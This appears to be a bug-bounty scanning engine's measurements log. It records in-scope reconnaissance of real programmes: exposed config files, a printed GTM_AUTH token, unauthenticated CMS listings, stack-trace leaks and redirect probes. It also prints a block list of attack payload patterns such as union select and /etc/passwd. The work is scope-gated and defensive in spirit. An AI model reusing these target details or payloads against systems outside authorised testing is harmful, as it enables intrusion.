# What Kataha has measured

This file exists because the objective asks for finding ability that is
*measurable*, and a number nobody wrote down is not a measurement. Everything here
came from runs against real programmes, in scope, with the scope gate and the
positive controls active.

## The funnel

```
candidates produced   : 3
judged by verification: 3
confirmed             : 3
candidate precision   : 1.0
```

Read that honestly: 3 of 3 is not precision 1.0, it is a sample of three. All three
are `static` verifications, which means the rule's precondition was re-read from the
same response and could not have failed. None is an `independent` confirmation.

The three came from one asset: `docs.gitlab.com` and `customers.gitlab.com`.

## What was scanned

| Programme | Assets probed | Refused by scope | Candidates |
|---|---|---|---|
| gitlab | 12 | 7 | 3 |
| shopify | 6 | 0 | 0 |
| vimeo | 6 | 0 | 0 |
| slack | 6 | 0 | 0 |
| kubernetes | 2 | 72 | 0 |
| omarchy | 1 | 0 | 0 |
| common_codes | 4 | 0 | 0 |
| wolt | 4 | 3 | 0 |
| anduril_industries | 4 | 0 | 0 |
| nebius_ai_vdp | 4 | 0 | 0 |
| 1win_com | 4 | 0 | 0 |
| prism_vdp | 4 | 16 | 0 |
| banco_plata | 4 | 0 | 0 |
| aegean_airlines_vdp | 4 | 0 | 0 |

**61 assets probed, 3 candidates, 0 confirmed vulnerabilities.**

Refusals are the number to look at first. `kubernetes` refusing 72 and
`prism_vdp` refusing 16 is the scope gate doing work that would otherwise have gone
to the target as an out-of-scope request.

## Enumeration

Certificate transparency, which touches no target at all:

| Scope | Names seen | In scope | Out of scope dropped |
|---|---|---|---|
| gitlab.com | 530 | 86 | 432 |
| shopify.io | 378 | 198 | — |
| shopifycloud.com | 838 | 817 | — |
| slack.com | 4,058 | 2 | — |

`slack.com` is the clearest evidence for the gate: 4,058 names on certificates,
2 of them covered by the declared scope. Without the filter, 4,056 out-of-scope
hostnames would have been resolved and probed.

## Takeover

3,504 hosts enumerated, 10 with a CNAME to a claimable provider, all 10 fetched and
found to be live resources. **0 takeovers.**

The trap worth recording: 940 of those hosts did not resolve. Treating "does not
resolve" as "takeover" would have produced 940 false positives. Internal hostnames
not resolving in public DNS is ordinary.

## What the rules produced, and what was thrown away

| Rule | Produced | Kept after reading | Why the rest were dropped |
|---|---|---|---|
| generic shape matching | 1,389 | 0 | matched ordinary member access |
| sibling by filename | 0 | 0 | no matching fixes in a shallow clone |
| sibling by function name | 0 | 0 | same |
| call-graph shared context | 1,098 → 2 | 0 | ubiquitous calls counted as shared purpose |
| source-to-sink (2-line window) | 19 | 0 | validated by the caller in another file |
| CORS / secret / cookie / takeover | 3 | 3 | one Google Maps key dropped as browser-public |

The pattern is consistent: the automated step narrows where to read, and the
reading decides. Every rule that skipped the reading produced noise.

## Programme selection

289 paying programmes were read against their policies:

- **17 forbid automated scanning outright** and are excluded before scoring
- **22 state a rate cap**, which the scanner now honours
- 235 say nothing about scanners

The first version of this check reported 0 programmes permitting automation, which
was a parser result rather than a fact about programmes. Policies state
prohibitions; they rarely state permission.

## The honest summary

Forty rounds produced a working engine, 318 tests, a scope gate that refuses
correctly, and one reportable candidate. They produced no paid finding.

The reason is structural and worth stating plainly: unauthenticated, single-request
checks do not reach the defects that pay. Those live behind authentication, in
authorization and business logic, and reaching them means creating accounts and
sending hundreds of requests to a third party. That is a different tool with a
different permission conversation, and it has not been built.

## Advisory ranges: what the data actually supports

The idea was to find products with a vulnerable range and no patched release --
"every published version is still affected". Three attempts, each defeated by a
different misreading of an absent field:

| Attempt | Claim | What it really meant |
|---|---|---|
| NVD CPE rows, no `first_patched` key | 105 products unpatched | the source cannot answer that question |
| GHSA duplicate advisory | mistune unpatched | the fix lives in the advisory it mirrors |
| GHSA 3.x range only | nuxt unpatched | maintainers patched 4.x and declined to backport |

After filtering all three, the corpus of 361 advisories (266 GHSA, 1000 ingested)
yields **159 product rows that carry a patched-version field, of which 3 are null.**
Those 3 were withdrawn by a registry check: the current PyPI/npm release sits
outside the vulnerable range, so the package is patched in practice.

**The measured conclusion: GHSA publishes a fix version about 98% of the time it
publishes a range.** Hunting for "no patch exists" through this feed cannot work at
scale, because the feed is built to record patches.

## Merging two feeds for one CVE

NVD and GHSA describe the same identifier differently, and keying on the identifier
alone meant whichever ingested last erased the other. Every `first_patched` value
disappeared as soon as an NVD run touched the same CVE. Products are now merged by
(ecosystem, package, range) and the row carrying a patched version wins regardless
of arrival order, so the question "is there a fix" keeps its data.

## The pattern across seven failures

Every silent wrongness in this project has the same shape: **an absent value read
as a negative fact.**

1. no `<script>` matched -> "no scripts on the page" (the pattern only accepted quoted attributes)
2. host did not resolve -> "takeover" (internal names do not resolve publicly, which is normal)
3. policy empty -> "no prohibition" (the detail endpoint nests attributes differently)
4. `git tag` failed -> "no release contains the fix" (wrong repository path)
5. `?id=40333169` -> a fix commit (a decimal row id is valid hex)
6. no `first_patched` key -> "no patch exists" (the source never had the field)
7. advisory is a duplicate -> "no patch exists" (the field belongs to the original)

The countermeasure that works is not more tests. It is making the three states
distinct in the type: **yes / no / cannot answer**, and refusing to let the third
collapse into the second.

## Making the artifact check able to say "no"

The first version of the published-artifact check reported "contains fix" for all 25
advisories it examined, because it looked for identifiers the fix added and those
identifiers were ordinary words: setuptools matched 258 of 519 files on a single
needle. A check that cannot fail proves nothing.

Two changes fixed that, and the effect is measurable on the same corpus:

| version of the check | landed | generic | missing | unknown |
|---|---|---|---|---|
| one tarball, identifiers only | 25 (all "contains_fix") | 0 | 0 | 0 |
| two tarballs, identifiers only | 31 | 29 | 0 | 15 |
| two tarballs, identifiers + added lines | **45** | **15** | **0** | **15** |

Comparing against the previous release removed the tautology: a name present in both
releases says nothing, and only the difference is evidence. Adding entire added lines
as fingerprints then made 14 more verdicts decidable, because a whole line is far
less likely to appear by accident than a word.

`generic` is now a verdict in its own right rather than a silent pass. Reporting it
as `landed` would have reproduced exactly the failure mode this project keeps
catching: an absent distinction read as a positive fact.


## The vantage point is part of the measurement

Bounty scopes name assets that this host cannot reach, and the first survey folded
them into "dead". Two separate corrections were needed.

**A name that does not resolve is not the same as a name that is filtered.**
`thueringer-foerderportal.eu` and `login.aufbaubank.de` resolve to 185.57.24.17 and
.15, then time out on both 443 and 80. TCP never completes, so nothing was learned
about the host; what was learned is that this vantage point is blocked. The survey
now records `no_dns`, `filtered`, `no_http` and `alive` separately.

**A WAF 403 says nothing about the asset behind it.** Of 47 assets the first
classified sweep called alive, 8 were Cloudflare or S3 refusals:

| class | assets |
|---|---|
| answer | 32 |
| blocked | 8 |
| missing | 6 |
| denied | 1 |
| no response | 8 |

Retrying all eight with a full browser header set (UA, Accept, Accept-Language,
Sec-Fetch-*) changed **none** of them. The block is about the vantage point, not the
request shape, so the honest response is not to chase a bypass but to stop counting
those assets as observed.

The report therefore separates `assessed` (answer or 404 — something was learned about
the host) from `unassessed` (blocked, denied or fault — something was learned about the
request). Coverage numbers use the first.


## Policies state requirements, not only prohibitions

Reading a policy for what it forbids is reading half of it.

Infomaniak's programme says the User-Agent must be `Infomaniak-YWH-Bugbounty` for
every request. The engine sent `kataha/0.1` on every probe and had no idea it was
out of compliance. `policyparse.required_user_agent` now reads the mandate, and both
the survey and the posture observer accept a per-programme agent.

The same policies state what they will not pay for, and those exclusions matter more
than the prohibitions when judging a result. Across the programmes opened this round:

| class | programmes excluding it (of 21 HackerOne) |
|---|---|
| clickjacking | 13 |
| best practice | 10 |
| self-XSS | 9 |
| missing security headers | 8 |
| email spoofing (SPF/DKIM/DMARC) | 8 |
| version disclosure | 7 |
| cookie flags | 6 |
| automated scanner output | 4 |

A posture sweep of 21 hosts produced 92 observations, every one of them in a class
that at least some programmes exclude by name. Reporting them would have spent
credibility on findings the programme had already answered. The correct verdict for
those assets is not "clean" and not "92 issues" -- it is "nothing reportable at this
depth".


## Discovery is gated, and the gate refuses good targets

Certificate transparency turned up 239 in-scope hosts across five apexes:

| programme | apex | names | in scope | new |
|---|---|---|---|---|
| vfs-global | vfsevisa.com | 94 | 90 | 90 |
| vfs-global | onevasco.com | 58 | 55 | 55 |
| superdrug | superdrug.com | 102 | 68 | 68 |
| superdrug | savers.co.uk | 26 | 15 | 15 |
| ezviz | ezviz.com | 13 | 11 | 11 |

The VFS Global names are the ones a researcher would want: `qataruat-app`,
`b2b-auth`, `uat-arms`, `uat-gbr`, `api-ops`. Their policy says "Do not use automated
scanners or tools that generate large amount of network traffic", and EZVIZ's says to
refrain from automated tools entirely. `facts(...).allowed` is false for both, so
156 of those 239 hosts are out of reach for this engine.

That is the correct outcome. The gate exists to be inconvenient.

superdrug's policy is boilerplate with no prohibition, so its 83 hosts were reachable.
Of 34 surveyed at one request per second:

| class | count |
|---|---|
| missing (404) | 17 |
| answer | 8 |
| denied (403) | 3 |
| blocked | 1 |
| filtered / no_dns / error | 5 |

The interesting answers were `appt-uat.healthclinics.superdrug.com` (200, no title),
`gp11022025.superdrug.com` (200, "Superdrug Video GP"), `apps d.superdrug.com`
(400 "Invalid URL") and `ccs.superdrug.com` (403, "SAP Commerce Cloud").
A UAT host answering 200 on the public internet is worth a closer look, and the run
stopped there rather than starting to guess.


## Acceptance environments are where the surface actually is

superdrug was solid: of 34 discovered hosts surveyed, 17 were 404, 8 answered, and
every one of the 8 was a static front end with a catch-all. Three rounds there
produced nothing reportable.

Port of Antwerp was different. Of 44 assets surveyed, 29 answered, and the names
gave away why: `register-accpt`, `servicedesk-accpt`, `webapps-test`,
`wiki-accpt`, `notula-accpt`, `maximo-accpt`. Every acceptance deployment is
publicly reachable, and one of them is not even the port's own product:

`notula-accpt.portofantwerpbruges.com` serves an Angular application titled
"Green Valley Suite" from nginx/1.27.1, and `/api/health` on it returns

```
401 {"message":"Unauthorized","messageCode":"error.401 UNAUTHORIZED", ...}
```

That is a live API, behind Tomcat, on a public acceptance host, requiring
authentication. A 401 is not a vulnerability and was not written up as one. What it
establishes is that the acceptance tier is real infrastructure rather than a parked
page, which is the precondition for anything else being worth a request.

The pattern is general: the same engine found nothing on the hardened production
estate and found a live API within one round of reaching the test estate.


## 7.7% of the named scope is a test environment

Reading 569 assets from 22 programmes across two platforms:

| marker in the name | assets | share |
|---|---|---|
| acceptance / test / uat / stage | 44 | 7.7% |
| api | 26 | 4.6% |
| admin / backoffice / hac | 4 | 0.7% |
| infrastructure (mail, vpn, jenkins) | 2 | 0.4% |

They are not spread evenly. Port of Antwerp had 24, Uphold 13, Visma 8, Infomaniak 7.
Nineteen of the 42 programmes opened could not be tested at all because their policy
forbids automated requests, so the real share is somewhere above this.

The number matters because of what happened when the engine followed it. Three rounds
on superdrug's production estate produced nothing: every host was a static front end
with a catch-all. One round on Port of Antwerp's acceptance names produced a live
Tomcat API behind a 401.

A marker is a hint, not a finding, and a name without one may still be interesting.
But when half the named scope of the internet's bounty programmes says "test" in the
hostname, that is where a researcher's first hours belong.


## Thirty rounds, one candidate, and a hit rate that finally means something

| measure | round 1 | round 30 |
|---|---|---|
| platforms connected | 0 | 3 of 4 (Bugcrowd scope still unresolved) |
| programmes opened | 0 | ~200 |
| paths probed | 0 | 2,931 |
| hosts probed | 0 | 416 |
| hosts refused by policy | 0 | 33 |
| credential candidates, raw | 0 | 8 |
| credential candidates that survived scrutiny | 0 | 3 |
| confirmed findings | 0 | 0 |

The three survivors are three Amplitude keys in a published source map on
`knowledge.cloud.coveo.com`, filed as a candidate and written up.

Thirteen source maps have now been fetched in full and scanned. Twelve contain
nothing. That is the honest rate: **one map in thirteen carries a credential**, and
finding it required eight raw matches, five of which were CSS class names, a library
placeholder, and four translation strings.

The lesson that repeats is not about secrets. It is that every detector this project
has built was wrong the first time it ran, and wrong in the same direction: it read
an absence of distinction as a positive fact. A 200 that was a catch-all. A 403 that
was a WAF. A resolution failure that was a multi-host row. A comment-free bundle that
was assumed to name no map. A token that was a CSS class.

## A runtime config file named the API the bundle never did

`www.superdrugmobile.com/register/env-config.js` is served publicly, 737 bytes, and
it carries the production values:

```
REACT_APP_SALES_PORTAL_API_DOMAIN: https://www.superdrugmobile.com/sales-portal-api/
REACT_APP_CMS_API_DOMAIN:          https://www.superdrugmobile.com/sales-portal-cms/
REACT_APP_SELFCARE_API_ENDPOINT:   https://www.superdrugmobile.com/dx/
REACT_APP_GTM_AUTH:                r8pffMy1NTUGB29e22P2PA
REACT_APP_GTM_PREVIEW:             env-1
```

The `.env` beside it is a build-time leftover holding localhost defaults, which is
why it looked harmless. This file is the one the browser actually reads, and it
names three API roots that the 1.4 MB bundle never spells out. That is the useful
part: a minified bundle builds its URLs at runtime, so the endpoints it talks to
are invisible, and the config file that supplies them is often public.

### The roots answer from a second server

| path | status | body |
|---|---|---|
| `/kataha-canary-check` | 404 | nginx 1.30.5 HTML, 153 bytes |
| `/sales-portal-api/` | 404 | `application/json`, 132 bytes, `requestId` |
| `/sales-portal-api/health` | 404 | `application/json`, 138 bytes, `requestId` |
| `/sales-portal-cms/` | 404 | empty, 0 bytes |

```
{"timestamp":"Oct 26, 2026, 6:01:04 AM","path":"/sales-portal-api/",
 "status":404,"error":"Not Found","requestId":"a2fc38f4-1073185"}
```

A JSON 404 with a request identifier is not nginx. A Spring-shaped service answers
behind the same hostname, reached through a path prefix, and it is not the static
site. That distinction was invisible until the 404 bodies were compared: the path
probe had recorded all four as `404` and moved on.

### What was and was not established

- The config file is public and discloses internal API layout and a non-empty
  `GTM_AUTH` paired with `GTM_PREVIEW`. Container preview access is the consequence;
  its severity is low and its exploitability was not tested.
- A second backend answers under `/sales-portal-api/`. Its root and a guessed health
  path both return a structured 404, so the prefix is routed but those two names are
  not resources.
- No endpoint was found that answers without authentication. The path list that
  reached this point was 49 names recovered from a source map, of which zero
  resolved as server routes.

### The measurement that changed

A 200 that reproduces the application shell is a client-side route. On this host
`/`, `/register/` and `/activate` are one 661-byte document, so against a 404
baseline every client route reads as a finding. The shell is now fetched once per
host and compared, and `/activate` stopped being a finding.

A 404 whose body differs from the catch-all is not the catch-all either. It is a
different server saying the same number, and that is how the second backend above
was found.

## The CMS names its assets to anyone who asks

`/sales-portal-cms/public/Superdrug/sales-portal/asset/search` answers without
authentication, 176 assets in 10,414 bytes:

```
tags: image 137, pdf 30, stylesheet 4, body-javascript 2, javascript 1, favicon 1
```

Each row carries only a reference and its tags -- no bodies, no URLs, no
metadata. Two rows name an environment:

```
gnatta-chatbot-jscript5-uat   [javascript]
test-reference                [pdf]
```

A production host serving a UAT-tagged chatbot script reference and a
test-reference asset is worth noting and is not worth reporting on its own. The
tags are the honest description of the impact: the list is a list.

### The part that took reading the source

The first call to this endpoint returned `[]` and looked like a dead end. The
map's `CmsResourceApi.ts` says otherwise:

```ts
const formattedReseller = reseller.charAt(0).toUpperCase() + reseller.slice(1)
const endpoint = joinUrl(cmsDomain, `/public/${formattedReseller}/${cmsProjectName}/asset/search`)
const withQueryParams = `${endpoint}?page=${search.pageNumber}&sort=priority&direction=DESC` + ...
```

`page` is not optional. Without it the endpoint answers `[]`, which is
indistinguishable from an endpoint with nothing to say. One required parameter was
the whole difference between a dead end and 176 assets.

### What the `/public/` prefix does and does not mean

| request | status |
|---|---|
| `/sales-portal-cms/public/superdrug/sales-portal/asset/search` | 200 |
| `/sales-portal-cms/superdrug/sales-portal/asset/search` | 404 |
| `/sales-portal-cms/public/Superdrug/sales-portal/asset/search` | 200 |

The prefix is enforced, so the resource is public by design, and the capitalised
and lowercase spellings both work, so the capitalisation in the source is a
convention rather than a control. Neither is a finding. Recording both matters
because the difference between "public by design" and "public by accident" is the
only thing that separates a report from a note.

## The content API holds exactly what the site shows

`/sales-portal-cms/public/Superdrug/sales-portal/content/search` answers without
authentication and pages cleanly to exhaustion:

| page | items | bytes |
|---|---|---|
| 0 | 100 | 317,357 |
| 1 | 100 | 138,106 |
| 2 | 9 | 3,714 |
| 3 | 0 | 2 |

**209 unique content references**, each carrying `reference`, `tags`, `hexColor`,
`jsonContent` and a rendered `htmlContent`. The HTML is the site's own markup, and
the image URLs inside it point back at the public asset endpoint:

```html
<div class="blog-post-card"><a href="/register/blog/blog-save-money-phone-bill"
  class="sp-card-blog-link">
  <div class="blog-post-card-image"
       style="background-image: url('.../public/Superdrug/sales-portal/asset/
blog-blog-save-money-phone-bill')"></div>
```

No draft, no unpublished block, no UAT-only page. The endpoint returns the public
content set and nothing else. That is the correct behaviour and it is worth
recording as such: the absence of a leak is a measurement, not a silence.

### The filter that lied

Scanning the 209 references for environment markers returned three:

```
sp-page-internal-error
sp-pane-latest-blog-post
sp-pane-latest-blog-post-home
```

All three are false. `internal` matched `internal-error`, an error page that is
public by definition, and `test` matched `latest`. A substring search over names
is the same mistake this project keeps making in different clothes: a coincidence
of characters read as a fact about a system.

The honest count of environment-named content is **zero**.

## The version endpoint is a cache token, and the asset endpoint serves bodies

Two things were established by reading the source rather than by probing, and
both changed what was worth doing.

### The version is not a selector

`SalesPortal.tsx` compares the endpoint's answer to a localStorage value and
refetches when they differ:

```ts
const optContentVersion = readLocalStorageItem("content-version", ...)
const maybeVersion = await fetchCmsContentVersion(props.cmsApiDomain, ...)
} else if (maybeVersion !== optContentVersion) {
    saveLocalStorageItem("content-version", optContentVersion)
    await refreshCmsContent()
}
```

No call site passes a version back to the server, and no URL in the bundle carries
a version segment or a version query parameter. The UUID is a cache-busting token.
There is no route by which an older version can be named, so the plan to fetch a
previous revision was dropped before a single request was spent on it.

### The asset endpoint returns bodies

```ts
const url = `${formattedDomain}/public/${formattedReseller}/${props.cmsProjectName}/asset/${resource.reference}`
await appendScriptToBody(url, undefined, undefined)
```

| reference | status | content type | body |
|---|---|---|---|
| `sdm-scripts` | 200 | `text/javascript` | a `checkElementExists` helper |
| `favicon` | 200 | `image/svg+xml` | 1,254 bytes of SVG |
| `kataha-canary-nonexistent` | 404 | `application/json` | see below |

```json
{"timestamp":"...","path":".../asset/kataha-canary-nonexistent",
 "status":404,"error":"Not Found","requestId":"15814b43-1753555",
 "message":"A resource with the given ID could not be found"}
```

The 404 is specific: it names the missing id, so the endpoint distinguishes
"no such asset" from "not allowed", and the canary confirms it.

### Why this is not a finding

Every reference that resolves is one the public search already listed. The asset
endpoint serves the bodies of the same public set, which is exactly what a public
content API is for. The canary shows that a name outside that set does not
resolve, so there is no evidence of a reference that answers without being public.

What would make it a finding: a reference that returns a body while being absent
from `/asset/search`. Establishing that requires guessing an unpublished name, and
guessing names against a live CMS is enumeration. The honest stopping point is
recorded here rather than crossed.

## A listing that loses items because its sort key is not unique

`/sales-portal-cms/public/Superdrug/sales-portal/asset/search` returns 176 records
for a full sweep at every page size tried, but the **set** it returns moves:

| page size | pages | fetched | distinct |
|---|---|---|---|
| 25 | 8 | 176 | 106 |
| 50 | 4 | 176 | 120 |
| 100 | 2 | 176 | 106 |

Three consecutive sweeps at pageSize=25:

| run | fetched | distinct | missing from the union |
|---|---|---|---|
| 1 | 176 | 104 | 28 |
| 2 | 176 | 104 | 28 |
| 3 | 176 | 104 | 28 |

Union across the three: **132**. Present in all three: **76**. So **56 references**
appear in some sweeps and not others, and no single sweep sees the whole collection.

### Why

Two identical requests differ in **96 of 100 positions**. The payload carries only
`reference` and `tags`; there is no `priority` field, yet the request is
`sort=priority&direction=DESC`. Sorting on an attribute that is not in the response
gives no unique tiebreaker, so the order is arbitrary and the page cursor lands on
different records each time.

A deterministic order is not available to a client either:

```
sort=priority     200   application/json   list of 25
sort=reference    400   application/json   ValidSorts validation failed
sort=nonexistent  400   application/json   ValidSorts validation failed
```

```json
{"status":400,"error":"Bad Request",
 "message":"Validation failed for method='...PublicController.searchFiles(...)'. Error count: 1",
 "errors":[{"codes":["ValidSorts.publicController#searchFiles.sort","ValidSorts.sort"]}]}
```

`reference` — the only field the payload actually contains — is **not** an accepted
sort key. So the one ordering that would be stable is rejected, and the ordering
that is accepted sorts on nothing.

### What it is worth

A content feed that omits ~30% of its records on any given read. For a client that
pages through it, the effect is missing content, not a security boundary crossing.
The severity is low and the class is logic, not access control.

### The measurement that had to be repaired first

The first version of this check compared the distinct count against the summed count
and called the difference a violation. Those are two different quantities and no
total is declared anywhere in the response, so the comparison had no meaning. The
invariant now returns `None` when no total is declared.

The second version read `sort=reference` as an empty list, because the probe caught
every exception and returned `[]`. It was a 400. An error read as an absence, for the
fifteenth time in this project.

## A listing of 144 records exposes 104 or 106 of them per sweep

`/sales-portal-cms/public/Superdrug/sales-portal/asset/search` permits exactly one
sort key. A rejected sort returns 400 carrying the permitted list:

```json
{"status":400,"message":"Validation failed for ... PublicController.searchFiles(...)",
 "errors":[{"codes":["ValidSorts.sort"],
            "arguments":[..., ["priority"], ...],
            "defaultMessage":"One or more sort options were not recognised"}]}
```

`priority` is the only permitted key. `reference` -- the only field the payload
actually contains -- is **not** sortable, and `priority` is not in the payload
either, so the order is computed from an internal value. That value ties.

Six consecutive sweeps at `pageSize=25`, each fetching 176 records:

| sweep | distinct | union |
|---|---|---|
| 1 | 104 | 104 |
| 2 | 106 | 144 |
| 3 | 104 | 144 |
| 4 | 106 | 144 |
| 5 | 104 | 144 |
| 6 | 106 | 144 |

The union **saturates at 144** after the second sweep and never grows again, so the
collection holds 144 records. Each sweep exposes 104 or 106 of them -- **72 to 74%**
-- alternating between exactly two orderings rather than varying freely. Which ~38
records are missing depends on which ordering the server happens to produce.

Ascending and descending sweeps confirm the tie independently: 105 distinct against
104, with 42 references only in ASC and 41 only in DESC, union 146.

### What a client experiences

Paging through this listing yields a different subset each pass, with no error and
no indication of truncation. A client cannot enumerate the collection and cannot
distinguish a complete result from a partial one. The class is logic, the severity
low: content is lost, no boundary is crossed.

### The measurement that had to be repaired

The first version of this check compared the distinct count against the summed count
and called the difference a violation -- two different quantities, and no total is
declared anywhere in the response. The second version read a 400 as an empty list,
because the probe caught every exception and returned `[]`. Both were mine, and both
were caught by re-measuring before believing the result.

## The listing is public by design, and two references are broken

`authz_gap` was the hypothesis: *a listing discloses objects the caller should not
see*, refuted by *each listed object is independently fetchable without a
credential*.

Every reference in the collection was fetched through `/asset/{reference}` with no
credential:

| outcome | count |
|---|---|
| 200 | 136 |
| 404 with the specific JSON body | 2 |
| client-side URL error (mine) | 4 |

The four `InvalidURL` results were my own fault: the references contain spaces
(`Back to School 980x260px-banner` and three siblings) and I did not percent-encode
them. Re-requested with `quote(name, safe="")`, three return 200 `image/jpeg` and one
(`VIP Banner Final 08.10`) returns 404.

So **136 of 140 resolve without a credential**. The hypothesis is refuted: the
listing names exactly the set the server will serve to anyone. The two that do not
resolve are:

```
VIP Banner Final 08.10                             404 application/json
pdf-promo-update-back-to-school-terms-and-conditions 404 application/json
```

That is a broken reference in a content feed -- a data-integrity note, not an
authorisation finding. The listing is public by design and behaves as such.

### The second time my own client produced the result

Four false `InvalidURL` failures look exactly like four broken references. The
difference is only visible if the client's own encoding is checked before the
server's answer is believed. This is the same shape as the `Accept` header that
produced a 406 I read as a target defect, and the byte-length comparison that called
two identical responses different.

## Every gated route on the posti account API is actually gated

The `identity_assumed` hypothesis -- *a route that should require authentication
answers without it*, refuted by *401 or 403 with a body of its own* -- was applied to
all thirteen remaining paths recovered from the source map:

| outcome | count | paths |
|---|---|---|
| 401 | 10 | `changename`, `changelanguage`, `changemarketing`, `changeorganizationphone`, `preferredname`, `organizations/1`, `registerconsumer/initverifyemail`, `registerconsumer/initverifyphone`, `registerconsumer/verifyphone`, `user/info` |
| 405 problem+json | 2 | `accountrecovery/code`, `acceptinvite/user` |
| 200, empty | 1 | `logout` |

**Refuted on every path.** The two 405s prove the routes exist and refuse the verb,
which is the strongest available evidence that they are reachable and guarded. The
one 200 is `logout`, which answers 200 to an unauthenticated caller because logging
out when not logged in is idempotent -- that is the correct behaviour, not an
opening.

Combined with the earlier round, that is **13 of 13** paths on this API group
returning a refusal rather than data. The account API of this programme is gated
consistently.

### What this means for the method

Three hypotheses have now been applied to live hosts and three have been refuted:

- `prefix_is_required` -- `/public/` is enforced, the bare path 404s
- `listed_resources_resolve` -- 136 of 140 listed references are fetchable without a
  credential, which is what the refutation predicted
- `identity_assumed` -- 13 of 13 gated routes are gated

A refuted hypothesis is a result, and three refutations on two well-built APIs is a
measurement: **the unauthenticated GET surface of these programmes is correctly
closed.** Continuing to probe it with more GETs will keep producing refutations.

The classes that remain unmeasured all require something the current method does not
do: a credential (IDOR, privilege escalation), a payload (injection, deserialisation),
a state change (CSRF, business logic), or concurrency (races). Those are decisions
about scope and method, not about effort.

## The first inert payloads, and five refusals to reflect

YG authorised payloads and put authenticated testing on hold. The line kept is: a
probe carries a payload but never fires one, changes no state, and is a GET.

The marker is a random token **wrapped in angle brackets**, because an alphanumeric
marker cannot be escaped and a probe that sends only the token learns nothing. The
first version of the module made that mistake and its own test caught it.

Five parameters of the CMS asset search, each given `<kataha8b6ea15ed9aa>`:

| parameter | status | reflected |
|---|---|---|
| `reference` | 200 | no |
| `tags` | 200 | no |
| `sort` | 400 | no |
| `direction` | 400 | no |
| `page` | 200 | no |

**Nothing is reflected.** Not encoded, not verbatim -- absent. The JSON responses carry
structured fields, and the 400 bodies name the permitted values rather than echoing
the rejected one, which is the correct way to reject input.

A JSON API that does not echo its input has no reflection surface to measure. That is
a result: `markup_injection` cannot be tested here because there is nothing to
inject into.

### What the module now refuses to do

`is_inert()` rejects `<script`, `javascript:`, `onerror=`, `onload=`, `union select`,
`drop table`, `sleep(`, `benchmark(` and `/etc/passwd`. The test asserts each of
those is refused, so the boundary between a question and an attack is enforced by
the suite rather than by my intention.

## 124 hosts redirect, and none of them carry the marker

`cross_site_authority` was applied for the first time. Of 416 recorded hosts, **124
return a redirect on `/`** (74 unreachable). Eight of those were probed with an inert
outside target across seven parameter names (`next`, `return_to`, `redirect`,
`returnUrl`, `redirect_uri`, `continue`, `url`):

```
held    portal.exoscale.com
held    platform.cloud.coveo.com
held    my.pressable.com
held    register.capital.com
held    www.superdrugmobile.com
held    app.fizzy.do
held    money.x.com
```

**Not one parameter moved the Location to the marker host.**

### The seven false findings that were mine

`app.basecamp.com` reported **all seven** parameters as offsite. Every Location was
`https://basecamp.com/` -- the site's own apex, reached from `app.basecamp.com`
whatever the query string says. The marker host `kataha….invalid` never appeared.

The judge compared the Location against the **request origin**, so any apex redirect
looked like an escape. The correct test is whether the host the probe named appears
in the Location. With that fixed the same seven become `held`, and the suite pins the
apex case by name.

That is the third time in three rounds that a measurement of mine, not the target,
produced the result. The pattern is consistent enough to state plainly: **when a probe
reports a violation, the first hypothesis to test is the probe.**

## Provenance reaches the store, and the old rows stay honest

The probe store recorded what was asked and never whose it was, so
`booking.mjrtheatres.com` sat with 84 recovered paths and no way to establish which
programme would authorise probing them.

The column existed after the last round but the callers did not fill it. All three
`record()` call sites now pass `platform` and `programme` from the collected asset,
and a sweep confirms it end to end:

| | probes | with provenance |
|---|---|---|
| before the sweep | 2,931 | 0 |
| after one sweep | 3,107 | 176 |

```
intigriti  marionnaud        92
intigriti  veriffbugbounty   77
intigriti  huisvesting        7
```

The one hit of the sweep carries its origin:

```
bdese.marionnaud.fr  /static/js/2.320443c9.chunk.js.map  intigriti/marionnaud
```

### The 2,931 rows that cannot be repaired

They keep an empty programme. That is the correct record of a gap: filling it from
the hostname would be a guess, and a guessed provenance is worse than a missing one
because it would authorise a probe that was never authorised.

### What the gap cost

A host without provenance cannot be probed again. Not because the probe would fail,
but because there is no way to show that it should not. The store was built to answer
"have I asked this before" and not "was I allowed to ask", and the second question
only became urgent once a host with 84 paths had no owner.

## A production bundle names an API host that reports itself as development

`bdese.marionnaud.fr` loads `main.ff712824.chunk.js`, whose source map sets
`baseURL: process.env.REACT_APP_API_BASE_URL`. No runtime-config file exists on the
host (six conventional paths all return the SPA shell), because a CRA build inlines
the value. Reading the built bundle instead gives exactly one absolute URL:

```
https://bdes-api.marionnaud.fr
```

That host is an explicit scope asset of the programme, and automation is permitted, so
the probe is authorised. Its root answers without a credential:

```json
{"name":"bdes-api","version":"1.5.0","env":"development",
 "instance":"fdp2np02nsl22e9ipae6uemfpbn1q5eh","request":"ynj9hn5z5gvly6mx"}
```

**A service descriptor naming `env: development` on the API the production front end
points at.** The response says development; whether the process is genuinely configured
that way is not established, and the wording matters -- this is a claim the server
makes, not one I verified.

### Every gated route leaks a stack trace

`/me`, `/users`, `/documents`, `/sections`, `/structure` all answer 401 with 1,122
bytes of JSON carrying a full Express stack:

```json
{"error":"HttpError","status":401,"message":"No refresh token found",
 "data":{"env":"development"},
 "stack":["HttpError: No refresh token found",
  "    at exports.checkAuth (/app/helpers/sessionManager.js:52:15)",
  "    at exports.isLogged (/app/controllers/middlewares.js:54:53)",
  "    at wrapper (/app/helpers/asyncExpress.js:34:36)",
  "    at Layer.handle [handle_request] (/app/node_modules/express/lib/router/layer.js:95:5)",
  ...]}
```

Filesystem layout, internal module names, middleware order and framework version are
all disclosed to an unauthenticated caller. `/login` and `/resetToken` answer 404 with
an HTML body, so they are front-end routes rather than API routes -- the 404s confirm
the API surface is the five gated paths plus the root.

### Severity, honestly

Information disclosure: **low at most, plausibly informational**. No credential was
obtained, no data was read, no boundary was crossed. The programme pays from Low
upward and excludes nothing by name, so this is reportable but marginal -- and a stack
trace in an error body is common enough that it may be treated as by-design.

The stronger reading is the combination: a production bundle, an API that calls itself
development, and verbose errors on every refusal. That is the shape of a system whose
error verbosity was never turned off for the deployment it ended up in.

### The surface is exactly what the bundle named

Sixteen conventional routes (`/health`, `/healthz`, `/readyz`, `/status`, `/version`,
`/metrics`, `/api-docs`, `/swagger.json`, `/openapi.json`, `/robots.txt`, `/logout`,
`/refresh`, `/token`, `/register`, `/config`, `/debug`) were probed against a canary
baseline. **All sixteen return the catch-all 404.**

So the unauthenticated surface of this API is: the root descriptor, and five routes
that refuse with a stack trace. Nothing else. A minimal, closed surface -- which is
the right shape, and is worth stating because "nothing else exists" is a measurement
that took sixteen requests to earn.

## A public bundle carries the key that decrypts user records

